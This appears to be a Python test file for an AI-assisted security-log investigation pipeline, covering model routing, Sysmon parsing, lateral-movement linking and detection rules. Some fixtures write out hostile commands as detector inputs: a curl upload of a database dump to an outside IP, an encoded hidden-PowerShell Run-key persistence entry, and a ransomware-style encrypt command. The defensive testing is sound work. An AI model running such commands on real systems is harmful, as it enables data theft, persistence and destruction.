from __future__ import annotations

import io
import json
import tempfile
import time
import unittest
import urllib.error
from email.message import Message
from pathlib import Path
from unittest import mock

from submission_agent.config import DEFAULT_ANALYZER, PipelineConfig, RuntimeEnv
from submission_agent.context.assembler import build_adjudicator_bundle
from submission_agent.detectors.sequence_detectors import ZeekReconBurstDetector
from submission_agent.detectors.universal_rules import evaluate_universal_rules
from submission_agent.env.baseline import CrossScenarioBaseline
from submission_agent.env.cluster_builder import _bridge_lateral_movement
from submission_agent.env.graph_builder import ScenarioEntityGraph
from submission_agent.env.models import DisjointSet, EntityCluster, ProcessNode, cluster_core_ids
from submission_agent.env.witness_extractor import cap_physical_ids
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.client import LLMResponse, OpenAICompatClient
from submission_agent.llm.router import ModelRouter, StructuredCallResult, calibrate_max_tokens
from submission_agent.orchestration.cluster_selection import select_deterministic_clusters
from submission_agent.orchestration.nodes.adjudicate import adjudicate_node
from submission_agent.orchestration.nodes.blindspot_audit import blindspot_audit_node
from submission_agent.orchestration.nodes.investigate import investigate_node
from submission_agent.orchestration.nodes.ta_attribute import ta_attribute_node
from submission_agent.orchestration.nodes.triage import triage_node
from submission_agent.orchestration.state import (
    InvestigationProposal,
    InvestigationState,
    ScenarioRunContext,
)
from submission_agent.orchestration.ta_calibrator import aggregate_voted_tactics
from submission_agent.parsers.windows_xml import parse_windows_xml_record
from submission_agent.schema import CandidateHit, IndexedRef, NormalizedEvent
from submission_agent.tools.basket import EvidenceBasket
from submission_agent.tools.forensic_tools import ForensicToolbox


class TestV15Features(unittest.TestCase):
    def test_three_family_routing_no_glm_strong_in_triage_and_low_cost_reservation(self) -> None:
        self.assertEqual(DEFAULT_ANALYZER, "aptagent_v25")
        cfg = PipelineConfig.load()
        self.assertEqual(cfg.analyzer, "aptagent_v25")
        self.assertEqual(calibrate_max_tokens("low", 2048), 3072)

        full_platform_models = [
            "deepseek-v4.1-flash",
            "glm-5.3-flash",
            "glm-5.3",
            "hy4-flash",
            "hy4",
        ]
        budget = BudgetTracker(max_budget_cny=10.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(
            base_url="http://localhost:9999/v1",
            api_key="dummy",
            budget=budget,
            max_retries=0,
        )
        router = ModelRouter(client=client, config=cfg, available_models=full_platform_models)
        self.assertEqual(set(router.available_models), set(full_platform_models))

        with mock.patch("urllib.request.urlopen", side_effect=OSError("mock_net")) as mocked_open:
            outcome = client.chat_completion_outcome(
                model="glm-5.3",
                messages=[{"role": "user", "content": "x" * 16000}],
                reasoning_effort="low",
                max_tokens=6144,
                scenario_budget_remaining_cny=0.14,
            )
            self.assertIsNone(outcome.response)
            self.assertEqual(mocked_open.call_count, 1)
        client._provider_cooldown_until.clear()

        graph = ScenarioEntityGraph("v15-routing")
        ev = NormalizedEvent(
            physical_id="p1",
            filepath="data/H1/ecar.json",
            linenumber=1,
            source_type="ecar",
            host="h1",
            timestamp=1704100000.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/tmp/implant",
            command_line="/tmp/implant",
        )
        graph.events["p1"] = ev
        graph.store.add_event(ev)
        graph.store.finalize()
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["h1"],
            start_ts=1704100000.0,
            end_ts=1704100005.0,
            score=5.0,
            event_ids=["p1"],
            core_witness_ids=["p1"],
            max_rule_score=0.70,
        )
        graph.clusters = [c1]
        graph.cluster_by_id = {"C001": c1}

        env = RuntimeEnv(
            answer_path="",
            data_path="",
            openai_base_url="http://localhost:9999/v1",
            openai_api_key="dummy",
            openai_models=full_platform_models,
        )
        ctx = ScenarioRunContext(
            scenario_name="v14-routing",
            index_path=Path("Label_Index.json"),
            data_dir=Path("data"),
            config=cfg,
            runtime_env=env,
            budget=budget,
            llm_client=client,
            scenario_budget_cny=2.0,
            scenario_deadline=time.monotonic() + 300.0,
            prebuilt_graph=graph,
        )

        called_models: list[tuple[str, str, int]] = []

        def _capture_call(**kwargs: object) -> StructuredCallResult:
            role = str(kwargs.get("role") or "")
            mdl = str(kwargs.get("model") or router.pick_model(role) or "")
            eff_ov = kwargs.get("effort_override")
            tok_ov = kwargs.get("max_tokens_override")
            eff, toks = router.resolve_effort_and_tokens(
                role,
                mdl,
                effort_override=str(eff_ov) if eff_ov is not None else None,
                max_tokens_override=int(tok_ov) if isinstance(tok_ov, int) else None,
            )
            called_models.append((role, mdl, toks))
            if eff == "low":
                if role in {"triage", "investigator", "blindspot_audit"}:
                    self.assertGreaterEqual(toks, 3072)
                else:
                    self.assertGreaterEqual(toks, 6144)
            resp = LLMResponse(
                content="{}",
                model=mdl,
                reasoning_effort=eff,
                prompt_tokens=10,
                completion_tokens=10,
                cost_cny=0.001,
            )
            if role == "triage":
                return StructuredCallResult(
                    ok=True,
                    data={"verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.9},
                    response=resp,
                    model=mdl,
                    effort=eff,
                    cost_cny=0.001,
                )
            if role == "blindspot_audit":
                return StructuredCallResult(
                    ok=True,
                    data={"action": "finalize", "verdict": "benign", "confidence": 0.9},
                    response=resp,
                    model=mdl,
                    effort=eff,
                    cost_cny=0.001,
                )
            if role == "investigator":
                return StructuredCallResult(
                    ok=True,
                    data={"action": "finalize", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.9},
                    response=resp,
                    model=mdl,
                    effort=eff,
                    cost_cny=0.001,
                )
            if role == "adjudicator":
                return StructuredCallResult(
                    ok=True,
                    data={"action": "verdict", "verdict": "attack", "confirmed_clusters": ["C001"]},
                    response=resp,
                    model=mdl,
                    effort=eff,
                    cost_cny=0.001,
                )
            return StructuredCallResult(
                ok=True,
                data={"tactics": [{"ta": "TA0002", "confidence": 0.9, "evidence_aliases": ["E1"]}]},
                response=resp,
                model=mdl,
                effort=eff,
                cost_cny=0.001,
            )

        state = InvestigationState(
            ctx=ctx,
            can_use_llm=True,
            graph=graph,
            basket=EvidenceBasket(graph),
            router=router,
            initial_clusters=[c1],
            rem_budget=2.0,
            scenario_deadline=ctx.scenario_deadline,
        )
        state.toolbox = ForensicToolbox(graph, state.basket)
        state.basket.register_visible_clusters(["C001"], is_initial=True)

        with mock.patch.object(router, "call_structured", side_effect=_capture_call):
            triage_node(state)
            blindspot_audit_node(state)
            investigate_node(state)
            adjudicate_node(state)
            ta_attribute_node(state)

        roles_seen = {role for role, _, _ in called_models}
        self.assertEqual(
            roles_seen,
            {"triage", "blindspot_audit", "investigator", "adjudicator", "ta_specialist"},
        )
        triage_calls = [m for r, m, _ in called_models if r == "triage"]
        adj_calls = [m for r, m, _ in called_models if r == "adjudicator"]
        ta_calls = [m for r, m, _ in called_models if r == "ta_specialist"]
        self.assertEqual(len(triage_calls), 4)
        self.assertEqual(triage_calls.count("deepseek-v4.1-flash"), 2)
        self.assertNotIn("glm-5.3", triage_calls)
        self.assertNotIn("hy4", triage_calls)
        self.assertIn("hy4-flash", triage_calls)
        self.assertIn("glm-5.3-flash", triage_calls)
        self.assertEqual(len(adj_calls), 3)
        self.assertEqual(set(adj_calls), {"deepseek-v4.1-flash", "glm-5.3", "hy4"})
        self.assertEqual(len(ta_calls), 5)
        self.assertLessEqual(ta_calls.count("glm-5.3"), 1)
        self.assertEqual(ta_calls.count("deepseek-v4.1-flash"), 2)
        self.assertEqual(ta_calls.count("hy4"), 2)
        self.assertEqual(set(ta_calls), {"deepseek-v4.1-flash", "glm-5.3", "hy4"})

    def test_exec_pid_isolation_and_no_cross_guid_process_merge(self) -> None:
        xml_a = (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            '<System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>1</EventID>'
            '<TimeCreated SystemTime="2025-01-01T10:00:00Z"/><Execution ProcessID="3392"/>'
            '<Channel>Microsoft-Windows-Sysmon/Operational</Channel><Computer>WKS-01</Computer></System>'
            '<EventData><Data Name="ProcessGuid">{aaaa-1111}</Data>'
            '<Data Name="Image">C:\\Windows\\System32\\TSTheme.exe</Data>'
            '<Data Name="CommandLine">TSTheme.exe</Data></EventData></Event>'
        )
        xml_b = (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            '<System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>1</EventID>'
            '<TimeCreated SystemTime="2025-01-01T10:00:01Z"/><Execution ProcessID="3392"/>'
            '<Channel>Microsoft-Windows-Sysmon/Operational</Channel><Computer>WKS-01</Computer></System>'
            '<EventData><Data Name="ProcessGuid">{bbbb-2222}</Data>'
            '<Data Name="Image">C:\\Users\\Public\\beacon.exe</Data>'
            '<Data Name="CommandLine">beacon.exe</Data></EventData></Event>'
        )
        ev_a = parse_windows_xml_record(IndexedRef("s1", "data/WKS-01/windows_event_sysmon.xml", 1), {"raw_text": xml_a}, source_type="sysmon")
        ev_b = parse_windows_xml_record(IndexedRef("s2", "data/WKS-01/windows_event_sysmon.xml", 2), {"raw_text": xml_b}, source_type="sysmon")
        self.assertEqual(ev_a.pid, "")
        self.assertEqual(ev_b.pid, "")
        self.assertEqual(ev_a.extra.get("exec_pid"), "3392")

        xml_ps = (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
            '<System><Provider Name="Microsoft-Windows-PowerShell"/><EventID>4104</EventID>'
            '<TimeCreated SystemTime="2025-01-01T10:00:02Z"/><Execution ProcessID="4455"/>'
            '<Channel>Microsoft-Windows-PowerShell/Operational</Channel><Computer>WKS-01</Computer></System>'
            '<EventData><Data Name="ScriptBlockText">Write-Host hi</Data></EventData></Event>'
        )
        ev_ps = parse_windows_xml_record(IndexedRef("ps1", "data/WKS-01/winps.xml", 1), {"raw_text": xml_ps}, source_type="win_xml")
        self.assertEqual(ev_ps.pid, "4455")

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            hdir = root / "data" / "WKS-01"
            hdir.mkdir(parents=True)
            (hdir / "windows_event_sysmon.xml").write_text(f"<Events>\n{xml_a}\n{xml_b}\n</Events>\n", encoding="utf-8")
            idx_path = root / "Label_Index.json"
            idx_path.write_text(
                json.dumps(
                    {
                        "s1": {"filepath": "data/WKS-01/windows_event_sysmon.xml", "linenumber": 1},
                        "s2": {"filepath": "data/WKS-01/windows_event_sysmon.xml", "linenumber": 2},
                    }
                ),
                encoding="utf-8",
            )
            graph = ScenarioEntityGraph.build(
                scenario_name="guid-iso",
                index_path=idx_path,
                data_dir=root / "data",
                baseline=CrossScenarioBaseline(num_online_scenarios=1),
            )
            self.assertEqual(len(graph.procs), 2)
            node_guids = {n.sysmon_guid for n in graph.procs.values()}
            self.assertEqual(node_guids, {"aaaa-1111", "bbbb-2222"})

    def test_lateral_bridge_preserves_system_service_child_and_caps_logins(self) -> None:
        graph = ScenarioEntityGraph("lat-sys")
        graph.ip_to_host["10.0.0.10"] = "wks-01"
        graph.ip_to_host["10.0.0.20"] = "wks-02"
        graph.host_to_ips["wks-01"].add("10.0.0.10")
        graph.host_to_ips["wks-02"].add("10.0.0.20")

        flow_ev = NormalizedEvent(
            physical_id="fl1",
            filepath="data/WKS-01/sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="wks-01",
            timestamp=1000.0,
            event_type="Sysmon:3",
            action="3",
            src_ip="10.0.0.10",
            dst_ip="10.0.0.20",
            dst_port="445",
        )
        graph.events["fl1"] = flow_ev
        for i in range(6):
            lpid = f"lg{i}"
            graph.events[lpid] = NormalizedEvent(
                physical_id=lpid,
                filepath="data/WKS-02/sec.xml",
                linenumber=i + 1,
                source_type="win_security",
                host="wks-02",
                timestamp=1001.0 + i,
                event_type="WinSec:4624",
                action="4624",
                user="alice",
                logon_id=f"0x999{i}",
                src_ip="10.0.0.10",
            )
            graph.logins_by_host_src_ip[("wks-02", "10.0.0.10")].append(lpid)

        src_node = ProcessNode(
            key="wks-01:p1",
            host="wks-01",
            image=r"C:\Users\Public\lat.exe",
            create_ts=999.0,
            flow_events=[flow_ev],
            has_novel_image=True,
        )
        scm_child = ProcessNode(
            key="wks-02:scm",
            host="wks-02",
            image=r"C:\Windows\System32\cmd.exe",
            parent_image=r"C:\Windows\System32\services.exe",
            user="SYSTEM",
            logon_id="0x3e7",
            create_ts=1003.0,
            rule_hits=[CandidateHit("scm1", "universal_rules", "DISC_ENUM", 0.78, ("TA0007",), "whoami")],
        )
        for n in (src_node, scm_child):
            graph.procs[n.key] = n

        dsu = DisjointSet()
        for k in graph.procs:
            dsu.find(f"P:{k}")
        lat_logins = _bridge_lateral_movement(
            graph,
            set(graph.procs.keys()),
            set(),
            {"wks-02": ([1003.0], ["wks-02:scm"])},
            {},
            dsu,
            set(),
        )
        self.assertEqual(dsu.find("P:wks-01:p1"), dsu.find("P:wks-02:scm"))
        self.assertLessEqual(len(lat_logins["wks-01:p1"]), 2)

    def test_empty_core_witness_never_falls_back_to_ambient_events(self) -> None:
        graph = ScenarioEntityGraph("empty-core")
        for pid in ("e1", "e2"):
            graph.events[pid] = NormalizedEvent(
                physical_id=pid,
                filepath="data/H1/sysmon.xml",
                linenumber=1,
                source_type="sysmon",
                host="h1",
                timestamp=100.0,
                event_type="Sysmon:10",
                action="10",
            )
        amb_cluster = EntityCluster(
            cluster_id="C001",
            hosts=["h1"],
            start_ts=100.0,
            end_ts=101.0,
            score=5.0,
            event_ids=["e1", "e2"],
            core_witness_ids=[],
            ambient_ids=["e1", "e2"],
            max_rule_score=0.92,
        )
        graph.clusters = [amb_cluster]
        graph.cluster_by_id = {"C001": amb_cluster}

        self.assertEqual(cluster_core_ids(amb_cluster), [])
        self.assertEqual(select_deterministic_clusters(graph), [])
        capped = cap_physical_ids(
            graph=graph,
            clusters=[amb_cluster],
            excluded_pids=set(),
            extra_ids=[],
            must_keep_ids=[],
            max_physical_ids=50,
            apply_cohesion=False,
        )
        self.assertEqual(capped, [])

    def test_persist_registry_run_and_linux_rules_and_dns_burst(self) -> None:
        ev_run = NormalizedEvent(
            physical_id="reg1",
            filepath="data/WKS/windows_event_sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="wks",
            event_type="Sysmon:13",
            action="13",
            image_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            target_path=r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Updater",
            extra={
                "Details": r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c "$x=...; powershell -Win Hidden -enc $x"'
            },
        )
        run_hits = evaluate_universal_rules(ev_run)
        self.assertTrue(any(h.rule_id == "PERSIST_REGISTRY_RUN" and h.score >= 0.88 for h in run_hits))

        ev_sudo_fetch = NormalizedEvent(
            physical_id="sud1",
            filepath="data/LNX/syslog.log",
            linenumber=1,
            source_type="syslog",
            host="lnx",
            event_type="syslog:sudo",
            action="sudo",
            user="admin",
            command_line="/usr/bin/wget -O rustdesk.deb -e use_proxy=yes -e https_proxy=https://192.168.50.254:3128 https://github.com/rustdesk/rustdesk/releases/download/1.2/rustdesk.deb",
        )
        fetch_hits = evaluate_universal_rules(ev_sudo_fetch)
        self.assertTrue(any(h.rule_id == "EXEC_LINUX_SUDO_REMOTE_FETCH" for h in fetch_hits))

        ev_upload = NormalizedEvent(
            physical_id="upl1",
            filepath="data/LNX/bash_history/root.bash_history",
            linenumber=1,
            source_type="bash_history",
            host="lnx",
            event_type="bash_history",
            action="EXEC",
            user="root",
            command_line="curl -sS -F file=@/tmp/.db_dump.tgz http://198.51.100.77:8443/upload",
        )
        upl_hits = evaluate_universal_rules(ev_upload)
        self.assertTrue(any(h.rule_id == "EXFIL_CMD_UPLOAD" for h in upl_hits))
        self.assertFalse(any(h.rule_id == "EXEC_LINUX_SUDO_REMOTE_FETCH" for h in upl_hits))

        det = ZeekReconBurstDetector()
        valid: set[str] = set()
        for i in range(10):
            pid = f"dns-{i}"
            valid.add(pid)
            det.observe(
                NormalizedEvent(
                    physical_id=pid,
                    filepath="data/SENSOR/conn.json",
                    linenumber=i + 1,
                    source_type="zeek_conn",
                    host="sensor",
                    timestamp=1765385000.0 + i * 1.5,
                    event_type="zeek:conn",
                    action="dns",
                    src_ip="143.88.5.12",
                    dst_ip="143.88.5.1",
                    dst_port="53",
                    extra={"orig_bytes": 130, "resp_bytes": 130},
                )
            )
        self.assertEqual(det.finalize(valid, anchor_ips_ts={}, novel_pids=valid), [])
        hits_unmapped = det.finalize(
            valid,
            anchor_ips_ts={},
            novel_pids=valid,
            unmapped_anchor_ts=[1765385761.0],
        )
        self.assertEqual(len(hits_unmapped), 10)
        self.assertTrue(all(h.rule_id == "RECON_NET_SCAN_BURST" for h in hits_unmapped))

    def test_event_groups_allowlist_and_ta_strong_single_rule_backfill(self) -> None:
        graph = ScenarioEntityGraph("grp-ta")
        pids: list[str] = []
        for idx, (et, src, tgt) in enumerate(
            [
                ("Sysmon:1", "sysmon", ""),
                ("Sysmon:1", "sysmon", ""),
                ("Sysmon:1", "sysmon", ""),
                ("Sysmon:1", "sysmon", ""),
                ("WinSec:4688", "win_security", ""),
                ("WinSec:4688", "win_security", ""),
                ("WinSec:4688", "win_security", ""),
                ("WinSec:4688", "win_security", ""),
                ("WinSec:4625", "win_security", ""),
                ("WinSec:4625", "win_security", ""),
                ("WinSec:4625", "win_security", ""),
                ("WinSec:4625", "win_security", ""),
                ("zeek:conn", "zeek_conn", ""),
                ("zeek:conn", "zeek_conn", ""),
                ("zeek:conn", "zeek_conn", ""),
                ("zeek:conn", "zeek_conn", ""),
                ("Sysmon:7", "sysmon", r"C:\Windows\System32\a.dll"),
                ("Sysmon:7", "sysmon", r"C:\Windows\System32\b.dll"),
                ("Sysmon:7", "sysmon", r"C:\Windows\System32\c.dll"),
                ("Sysmon:7", "sysmon", r"C:\Windows\System32\d.dll"),
            ],
            start=1,
        ):
            pid = f"ev-{idx}"
            pids.append(pid)
            graph.events[pid] = NormalizedEvent(
                physical_id=pid,
                filepath="data/H1/log",
                linenumber=idx,
                source_type=src,
                host="h1",
                timestamp=100.0 + idx,
                event_type=et,
                action="x",
                image_path=r"C:\Tools\app.exe",
                target_path=tgt,
            )
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["h1"],
            start_ts=100.0,
            end_ts=130.0,
            score=5.0,
            event_ids=pids,
            core_witness_ids=pids,
        )
        basket = EvidenceBasket(graph)
        msgs_pt, zero_blind = build_adjudicator_bundle(
            graph=graph,
            basket=basket,
            confirmed_clusters=[c1],
            extra_pids=[],
            excluded_pids=set(),
            attack_summary="check",
            pid_to_clusters={},
        )
        self.assertTrue(zero_blind)
        self.assertIn("=== CLUSTER C001 [PROPOSED]", msgs_pt[1]["content"])
        self.assertIn("E20 | Sysmon:7", msgs_pt[1]["content"])

        ev_wipe = NormalizedEvent(
            physical_id="w1",
            filepath="data/LNX/ecar.json",
            linenumber=1,
            source_type="ecar",
            host="lnx",
            timestamp=200.0,
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            command_line="/lib64/ld-linux-x86-64.so.2 /opt/donotcry encrypt /media/data/Images",
        )
        ev_disc = NormalizedEvent(
            physical_id="d1",
            filepath="data/LNX/bash_history/u.bash_history",
            linenumber=2,
            source_type="bash_history",
            host="lnx",
            timestamp=205.0,
            event_type="bash_history",
            action="EXEC",
            command_line="whoami",
        )
        hits = {
            "w1": [
                CandidateHit("w1", "universal_rules", "STEALTH_ARTIFACT_WIPE", 0.88, ("TA0005",), "ld-linux"),
                CandidateHit("w1", "universal_rules", "IMPACT_RECOVERY_INHIBIT", 0.94, ("TA0040",), "encrypt"),
            ]
        }
        voted = aggregate_voted_tactics(
            [
                [
                    {"ta": "TA0040", "confidence": 0.95, "evidence_aliases": ["E1"]},
                    {"ta": "TA0007", "confidence": 0.88, "evidence_aliases": ["E2"]},
                ],
                [
                    {"ta": "TA0040", "confidence": 0.92, "evidence_aliases": ["E1"]},
                ],
            ],
            alias_to_pid={"E1": "w1", "E2": "d1"},
            confirmed_ids=["w1", "d1"],
            events_by_id={"w1": ev_wipe, "d1": ev_disc},
            rule_hits_by_id=hits,
            ta_evidence_limit=3,
        )
        self.assertIn("TA0040", voted)
        self.assertIn("TA0005", voted)
        self.assertEqual(voted["TA0005"], ["w1"])
        self.assertNotIn("TA0007", voted)

    def test_ta_top3_guarantees_primary_rule_anchor_evidence(self) -> None:
        evs = {
            "e1": NormalizedEvent(
                physical_id="e1",
                filepath="sysmon.xml",
                linenumber=1,
                source_type="sysmon",
                host="wks",
                timestamp=100.0,
                event_type="Sysmon:1",
                action="1",
                actor_id="a1",
            ),
            "e2": NormalizedEvent(
                physical_id="e2",
                filepath="winsec.xml",
                linenumber=2,
                source_type="win_security",
                host="wks",
                timestamp=120.0,
                event_type="WinSec:4688",
                action="4688",
                actor_id="a2",
            ),
            "e3": NormalizedEvent(
                physical_id="e3",
                filepath="ecar.json",
                linenumber=3,
                source_type="ecar",
                host="wks",
                timestamp=140.0,
                event_type="eCAR:PROCESS:TERMINATE",
                action="TERMINATE",
                actor_id="a3",
            ),
            "r1": NormalizedEvent(
                physical_id="r1",
                filepath="sysmon.xml",
                linenumber=4,
                source_type="sysmon",
                host="wks",
                timestamp=160.0,
                event_type="Sysmon:13",
                action="13",
                actor_id="a4",
            ),
        }
        hits = {
            "r1": [CandidateHit("r1", "universal_rules", "PERSIST_REGISTRY_RUN", 0.90, ("TA0003",), "run key")]
        }
        voted = aggregate_voted_tactics(
            [
                [{"ta": "TA0003", "confidence": 0.92, "evidence_aliases": ["E3", "E1", "E2"]}],
                [{"ta": "TA0003", "confidence": 0.90, "evidence_aliases": ["E3", "E1", "E2"]}],
            ],
            alias_to_pid={"E1": "e1", "E2": "e2", "E3": "e3", "E4": "r1"},
            confirmed_ids=["e1", "e2", "e3", "r1"],
            events_by_id=evs,
            rule_hits_by_id=hits,
            ta_evidence_limit=3,
        )
        self.assertIn("TA0003", voted)
        self.assertEqual(len(voted["TA0003"]), 3)
        self.assertEqual(set(voted["TA0003"]), {"e1", "e2", "e3"})
        self.assertNotIn("r1", voted["TA0003"])
        self.assertNotEqual(voted["TA0003"][0], "e3")

        voted_partial = aggregate_voted_tactics(
            [
                [{"ta": "TA0003", "confidence": 0.92, "evidence_aliases": ["E3", "E1"]}],
                [{"ta": "TA0003", "confidence": 0.90, "evidence_aliases": ["E3", "E1"]}],
            ],
            alias_to_pid={"E1": "e1", "E2": "e2", "E3": "e3", "E4": "r1"},
            confirmed_ids=["e1", "e2", "e3", "r1"],
            events_by_id=evs,
            rule_hits_by_id=hits,
            ta_evidence_limit=3,
        )
        self.assertIn("r1", voted_partial["TA0003"])

        voted_with_r1 = aggregate_voted_tactics(
            [
                [{"ta": "TA0003", "confidence": 0.92, "evidence_aliases": ["E3", "E1", "E2", "E4"]}],
                [{"ta": "TA0003", "confidence": 0.90, "evidence_aliases": ["E3", "E1", "E2", "E4"]}],
            ],
            alias_to_pid={"E1": "e1", "E2": "e2", "E3": "e3", "E4": "r1"},
            confirmed_ids=["e1", "e2", "e3", "r1"],
            events_by_id=evs,
            rule_hits_by_id=hits,
            ta_evidence_limit=3,
        )
        self.assertIn("r1", voted_with_r1["TA0003"])
        self.assertNotIn("e3", voted_with_r1["TA0003"])

    def test_remote_budget_exceeded_fuses_and_blocks_unverified_triage_fallback(self) -> None:
        budget = BudgetTracker(max_budget_cny=5.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(
            base_url="http://localhost:9999/v1",
            api_key="dummy",
            budget=budget,
            max_retries=1,
        )
        err_body = b'{"error":{"message":"Budget has been exceeded!","type":"budget_exceeded","code":"422"}}'
        http_err = urllib.error.HTTPError(
            url="http://localhost:9999/v1/chat/completions",
            code=422,
            msg="Unprocessable Entity",
            hdrs=Message(),
            fp=io.BytesIO(err_body),
        )
        with mock.patch("urllib.request.urlopen", side_effect=http_err) as mocked:
            r1 = client.chat_completion_outcome(
                model="deepseek-v4.1-flash",
                messages=[{"role": "user", "content": "hi"}],
                reasoning_effort="none",
            )
            r2 = client.chat_completion_outcome(
                model="glm-5.3",
                messages=[{"role": "user", "content": "hi"}],
                reasoning_effort="low",
            )
            self.assertIsNone(r1.response)
            self.assertIsNone(r2.response)
            self.assertTrue(budget.is_hard_fused())
            self.assertEqual(budget.remaining_cny, 0.0)
            self.assertEqual(mocked.call_count, 1)

        graph = ScenarioEntityGraph("triage-only-benign")
        ev = NormalizedEvent(
            physical_id="b1",
            filepath="data/H1/sysmon.xml",
            linenumber=1,
            source_type="sysmon",
            host="h1",
            timestamp=100.0,
            event_type="Sysmon:1",
            action="1",
            image_path=r"C:\Windows\System32\powershell.exe",
        )
        graph.events["b1"] = ev
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["h1"],
            start_ts=100.0,
            end_ts=101.0,
            score=2.0,
            event_ids=["b1"],
            core_witness_ids=["b1"],
            max_rule_score=0.55,
        )
        graph.clusters = [c1]
        graph.cluster_by_id = {"C001": c1}
        cfg = PipelineConfig.load()
        env = RuntimeEnv("", "", "http://localhost:9999/v1", "k", ["deepseek-v4.1-flash"])
        ctx = ScenarioRunContext(
            scenario_name="triage-only-benign",
            index_path=Path("Label_Index.json"),
            data_dir=Path("data"),
            config=cfg,
            runtime_env=env,
            budget=budget,
            llm_client=client,
            scenario_budget_cny=1.0,
        )
        basket = EvidenceBasket(graph)
        state = InvestigationState(
            ctx=ctx,
            can_use_llm=True,
            graph=graph,
            basket=basket,
            toolbox=ForensicToolbox(graph, basket),
            router=ModelRouter(client=client, config=cfg, available_models=["deepseek-v4.1-flash"]),
            deterministic_clusters=[],
            proposal=InvestigationProposal(
                verdict="attack",
                confirmed_clusters=[c1],
                confidence=0.8,
                from_triage_fallback=True,
            ),
            rem_budget=1.0,
        )
        adjudicate_node(state)
        self.assertEqual(state.mode, "adjudicator_benign")
        self.assertIsNotNone(state.final_prediction)
        assert state.final_prediction is not None
        self.assertEqual(state.final_prediction.physical_id_set, [])


if __name__ == "__main__":
    unittest.main()
